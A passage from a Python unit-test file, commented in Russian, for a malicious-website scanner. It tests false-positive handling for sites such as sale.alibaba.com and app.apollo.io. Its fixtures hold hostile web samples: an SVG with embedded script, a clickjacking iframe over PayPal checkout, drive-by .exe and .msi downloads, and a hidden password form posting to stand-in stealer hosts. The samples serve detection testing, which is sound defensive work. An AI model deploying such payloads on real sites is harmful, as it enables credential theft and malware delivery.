            unpack_res=unpack_content("https://mature-site.example/", meta_refresh_html, []),
            ssl_valid=True,
            domain_age_days=1500,
        )
        self.assertLessEqual(score_cap, 35)
        self.assertNotEqual(verdict_cap, "DANGEROUS")
        self.assertNotEqual(verdict_cap, "CRITICAL")

        # 7) Tranco Top-100k мягкий репутационный буфер (отдельно от Top-10k полного доверия)
        with tempfile.TemporaryDirectory() as tmpdir:
            mgr = IntelFeedsManager(data_dir=Path(tmpdir))
            mgr.set_in_memory_feeds(
                tranco_domains={"top10k-site.com"},
                tranco_soft_domains={"top100k-partner.com", "github.io"},
            )
            self.assertTrue(mgr.is_tranco_reputable_host("top10k-site.com", "top10k-site.com"))
            self.assertFalse(mgr.is_tranco_reputable_host("top100k-partner.com", "top100k-partner.com"))
            self.assertTrue(mgr.is_tranco_soft_reputable_domain("top100k-partner.com", "top100k-partner.com"))
            self.assertFalse(mgr.is_tranco_soft_reputable_domain("evil.github.io", "github.io"))

        orig_t = intel_feeds._tranco_domains
        orig_ts = intel_feeds._tranco_soft_domains
        try:
            intel_feeds.set_in_memory_feeds(
                tranco_domains={"google.com"},
                tranco_soft_domains={"whatsappbusiness.com"},
            )
            url_soft = analyze_url(
                "https://whatsappbusiness.com/",
                "https://whatsappbusiness.com/",
                ["https://whatsappbusiness.com/"],
            )
            self.assertFalse(url_soft.is_trusted_domain)
            self.assertTrue(url_soft.is_soft_reputable_domain)
            score_soft, verdict_soft, _, _ = compute_contextual_risk(
                url_res=url_soft,
                dom_res=dom_rich,
                js_res=js_wa,
                web3_res=web3_wa,
                unpack_res=unpack_wa,
                ssl_valid=True,
                domain_age_days=None,
            )
            self.assertEqual(verdict_soft, "SAFE")
            self.assertLessEqual(score_soft, 15)
        finally:
            intel_feeds._tranco_domains = orig_t
            intel_feeds._tranco_soft_domains = orig_ts

    # =========================================================================
    # 29. Реальный кейс sale.alibaba.com: статические SVG Data-URI иконки и
    #     технические CDN-фреймы (Tranco Top-10k) без ослабления Clickjacking/SVG XSS
    # =========================================================================
    def test_benign_svg_data_uri_and_tranco_cdn_hidden_iframes(self) -> None:
        import base64
        from backend.intel_feeds import intel_feeds

        # 1) Статическая SVG-иконка в base64 Data-URI НЕ должна считаться скрытым пейлоадом
        benign_svg = (
            '<svg preserveAspectRatio="none" viewBox="0 0 20 20" fill="none" '
            'xmlns="http://www.w3.org/2000/svg"><path d="M10.822 3.345 17.477 10l-6.655 6.655"/></svg>'
        )
        benign_svg_b64 = base64.b64encode(benign_svg.encode("utf-8")).decode("ascii")
        alibaba_html = (
            f'<html><body><img src="data:image/svg+xml;base64,{benign_svg_b64}" alt="arrow">'
            '<iframe id="localstorage-proxy-ifr-alibabadotcom3" '
            'src="//s.alicdn.com/@g/big-brother/sentry/store-proxy2.html?iframe_delete=true" '
            'style="display:none;width:0;height:0"></iframe>'
            "<h1>Alibaba Spring Sale</h1></body></html>"
        )

        unpack_benign = unpack_content("https://sale.alibaba.com/p/fy26_sp_prod/index.html", alibaba_html, [])
        self.assertEqual(unpack_benign.unpacked_fragments, [])

        # 2) Вредоносный SVG Data-URI со встроенным <script> ПО-ПРЕЖНЕМУ распаковывается и ловится
        evil_svg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'
        evil_svg_b64 = base64.b64encode(evil_svg.encode("utf-8")).decode("ascii")
        evil_svg_html = f'<html><body><img src="data:image/svg+xml;base64,{evil_svg_b64}"></body></html>'
        unpack_evil = unpack_content("https://unknown-site.example/", evil_svg_html, [])
        self.assertTrue(unpack_evil.unpacked_fragments)
        dom_evil_svg = analyze_dom(
            "https://unknown-site.example/",
            evil_svg_html,
            unpack_evil.unpacked_fragments,
            [],
            False,
        )
        self.assertIn("DOM_SVG_EMBEDDED_SCRIPT", {f.id for f in dom_evil_svg.findings})

        # 3) Полный сценарий sale.alibaba.com с s.alicdn.com в Tranco Top-10k -> SAFE (0)
        orig_t = intel_feeds._tranco_domains
        orig_ts = intel_feeds._tranco_soft_domains
        try:
            intel_feeds.set_in_memory_feeds(
                tranco_domains={"alibaba.com", "alicdn.com", "paypal.com"},
            )
            url_ali = analyze_url(
                "https://sale.alibaba.com/p/fy26_sp_prod/index.html",
                "https://sale.alibaba.com/p/fy26_sp_prod/index.html",
                ["https://sale.alibaba.com/p/fy26_sp_prod/index.html"],
            )
            dom_ali = analyze_dom(
                "https://sale.alibaba.com/p/fy26_sp_prod/index.html",
                alibaba_html,
                unpack_benign.unpacked_fragments,
                [],
                url_ali.is_trusted_domain,
            )
            self.assertNotIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_ali.findings})
            score_ali, verdict_ali, _, _ = compute_contextual_risk(
                url_res=url_ali,
                dom_res=dom_ali,
                js_res=analyze_js(alibaba_html, [], [], False),
                web3_res=analyze_web3(alibaba_html, [], [], False),
                unpack_res=unpack_benign,
                ssl_valid=True,
                domain_age_days=9855,
            )
            self.assertEqual(verdict_ali, "SAFE")
            self.assertEqual(score_ali, 0)

            # 4) Clickjacking (полноразмерный opacity:0 iframe на Tranco-домен paypal.com) ПО-ПРЕЖНЕМУ ловится!
            clickjack_html = (
                '<html><body><iframe src="https://www.paypal.com/checkout" '
                'style="opacity:0;width:800px;height:600px"></iframe></body></html>'
            )
            dom_cj = analyze_dom("https://evil-clickjack.example/", clickjack_html, [], [], False)
            self.assertIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_cj.findings})

            # 5) Скрытый 0x0 iframe на UGC-домен (github.io) ПО-ПРЕЖНЕМУ ловится!
            ugc_iframe_html = (
                '<html><body><iframe src="https://evil.github.io/gate" '
                'width="0" height="0" style="display:none"></iframe></body></html>'
            )
            dom_ugc = analyze_dom("https://some-site.example/", ugc_iframe_html, [], [], False)
            self.assertIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_ugc.findings})
        finally:
            intel_feeds._tranco_domains = orig_t
            intel_feeds._tranco_soft_domains = orig_ts

    # =========================================================================
    # 30. Реальный кейс app.apollo.io: Drive-by Download без сквозного .*,
    #     фильтр SaaS-телеметрии (Sentry/Auth) в Headless POST и whitespace hex-escape
    # =========================================================================
    def test_apollo_false_positives_drive_by_sentry_post_and_whitespace_hex(self) -> None:
        from backend.headless import HeadlessInspectResult, evaluate_headless_telemetry

        # 1) Минифицированный бандл с location.href=e.url и строкой "resource.img" + regex пробелов \x09\x0a\x0b\x0c\x0d\x20
        apollo_bundle = (
            'function nav(e){location.href=e.url}'
            'var cfg={icon:"resource.img",ws:/[\\x09\\x0a\\x0b\\x0c\\x0d\\x20]+/g};'
            'var blobUrl=URL.createObjectURL(new Blob(["ok"]));'
        )
        unpacked = unpack_content("https://app.apollo.io/", "<html><body>App</body></html>", [apollo_bundle])
        self.assertEqual(unpacked.unpacked_fragments, [])

        js_apollo = analyze_js("<html><body>App</body></html>", [apollo_bundle], unpacked.unpacked_fragments, False)
        self.assertNotIn("JS_DRIVE_BY_DOWNLOAD", {f.id for f in js_apollo.findings})

        # 2) Реальный Drive-by Download (a.download="patch.exe" и location.href="https://evil.xyz/drop.exe") ловится!
        for malicious_dl_js in (
            'const a=document.createElement("a");a.download="Invoice_Update.exe";a.click();',
            'window.location.href = "https://cdn-drop.xyz/installer.msi?v=1";',
        ):
            with self.subTest(malicious_dl=malicious_dl_js):
                js_bad = analyze_js("", [malicious_dl_js], [], False)
                self.assertIn("JS_DRIVE_BY_DOWNLOAD", {f.id for f in js_bad.findings})

        # 3) Реальный hex-encoded payload (не пробелы!) по-прежнему распаковывается
        hex_payload_js = r'var s = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x76\x69\x6c\x2e\x63\x6f\x6d";'
        unpacked_hex = unpack_content("https://evil.example/", "", [hex_payload_js])
        self.assertTrue(any("https://evil.com" in frag for frag in unpacked_hex.unpacked_fragments))

        # 4) Headless POST в Sentry / Datadog / Auth0 на странице с полем пароля -> НЕТ HEADLESS_FOREIGN_POST_EXFIL
        hl_benign = HeadlessInspectResult(
            executed=True,
            dynamic_password_inputs=1,
            external_post_requests=[
                "https://sentry.io/api/222018/envelope/?sentry_version=7&sentry_key=abc",
                "https://browser-intake-datadoghq.com/api/v2/rum",
                "https://company.auth0.com/oauth/token",
            ],
        )
        evaluate_headless_telemetry(hl_benign, "https://app.apollo.io/#/login")
        self.assertNotIn("HEADLESS_FOREIGN_POST_EXFIL", {f.id for f in hl_benign.findings})

        # 5) Headless POST на неизвестный домен (или по HTTP) со страницы с полем пароля -> HEADLESS_FOREIGN_POST_EXFIL!
        hl_evil = HeadlessInspectResult(
            executed=True,
            dynamic_password_inputs=1,
            external_post_requests=[
                "https://sentry.io/api/222018/envelope/",
                "https://stealer-drop.xyz/collect.php",
            ],
        )
        evaluate_headless_telemetry(hl_evil, "https://phish-portal.example/login")
        self.assertIn("HEADLESS_FOREIGN_POST_EXFIL", {f.id for f in hl_evil.findings})

    # =========================================================================
    # 31. Доказательный скоринг (Evidence-Based): безвредный atob(JSON),
    #     Blob WebWorker в SPA и Tranco Top-10k / webhook-фильтр в Headless POST
    # =========================================================================
    def test_evidence_based_unpack_spa_worker_and_headless_tranco_post(self) -> None:
        import base64
        from backend.headless import HeadlessInspectResult, evaluate_headless_telemetry
        from backend.intel_feeds import intel_feeds

        # 1) Обычный atob() с JSON-конфигом (без форм/скриптов/угроз) -> SAFE (0), без UNPACK_HIDDEN_PAYLOAD
        cfg_b64 = base64.b64encode(b'{"theme":"dark","locale":"en-US","featureFlags":[1,2,3]}').decode("ascii")
        benign_atob_js = f'const cfg = JSON.parse(atob("{cfg_b64}")); console.log(cfg.theme);'
        score_cfg, verdict_cfg, _, ids_cfg = _run_static_pipeline(
            "https://saas-app.example/",
            "<html><body><h1>Dashboard</h1></body></html>",
            [benign_atob_js],
        )
        self.assertNotIn("UNPACK_HIDDEN_PAYLOAD", ids_cfg)
        self.assertEqual(verdict_cfg, "SAFE")
        self.assertEqual(score_cfg, 0)

        # 2) Вредоносный atob() со скрытой формой пароля -> UNPACK_HIDDEN_PAYLOAD + CRITICAL
        evil_b64 = base64.b64encode(b'<form action="https://steal.xyz"><input type="password"></form>').decode("ascii")
        evil_atob_js = f'document.body.innerHTML = atob("{evil_b64}");'
        score_ev, verdict_ev, _, ids_ev = _run_static_pipeline(
            "https://evil-loader.example/",
            "<html><body><h1>Loading</h1></body></html>",
            [evil_atob_js],
        )
        self.assertIn("UNPACK_HIDDEN_PAYLOAD", ids_ev)
        self.assertEqual(verdict_ev, "CRITICAL")
        self.assertGreaterEqual(score_ev, 80)

        # 3) Одиночный Blob WebWorker в обычном SPA -> SAFE (12, low), не ложный SUSPICIOUS
        worker_js = 'const w = new Worker(URL.createObjectURL(new Blob(["self.onmessage=()=>{}"])));'
        score_w, verdict_w, _, ids_w = _run_static_pipeline(
            "https://spa-editor.example/",
            "<html><body><h1>Editor</h1></body></html>",
            [worker_js],
        )
        self.assertIn("JS_DYNAMIC_WORKER_OR_IMPORT", ids_w)
        self.assertEqual(verdict_w, "SAFE")
        self.assertLessEqual(score_w, 15)

        # 4) Headless POST: Tranco Top-10k (не-UGC) HTTPS-домен -> безопасно,
        #    а Google Forms / webhook.site -> ПО-ПРЕЖНЕМУ HEADLESS_FOREIGN_POST_EXFIL
        orig_t = intel_feeds._tranco_domains
        orig_ts = intel_feeds._tranco_soft_domains
        try:
            intel_feeds.set_in_memory_feeds(tranco_domains={"cloudflare.com", "google.com"})
            hl_tranco = HeadlessInspectResult(
                executed=True,
                dynamic_password_inputs=1,
                external_post_requests=["https://beacon.cloudflare.com/rum"],
            )
            evaluate_headless_telemetry(hl_tranco, "https://enterprise-app.example/login")
            self.assertNotIn("HEADLESS_FOREIGN_POST_EXFIL", {f.id for f in hl_tranco.findings})

            hl_webhook = HeadlessInspectResult(
                executed=True,
                dynamic_password_inputs=1,
                external_post_requests=[
                    "https://docs.google.com/forms/d/e/1FAIpQLScFakePhish/formResponse",
                ],
            )
            evaluate_headless_telemetry(hl_webhook, "https://phish-site.example/login")
            self.assertIn("HEADLESS_FOREIGN_POST_EXFIL", {f.id for f in hl_webhook.findings})
        finally:
            intel_feeds._tranco_domains = orig_t
            intel_feeds._tranco_soft_domains = orig_ts


if __name__ == "__main__":
    unittest.main()
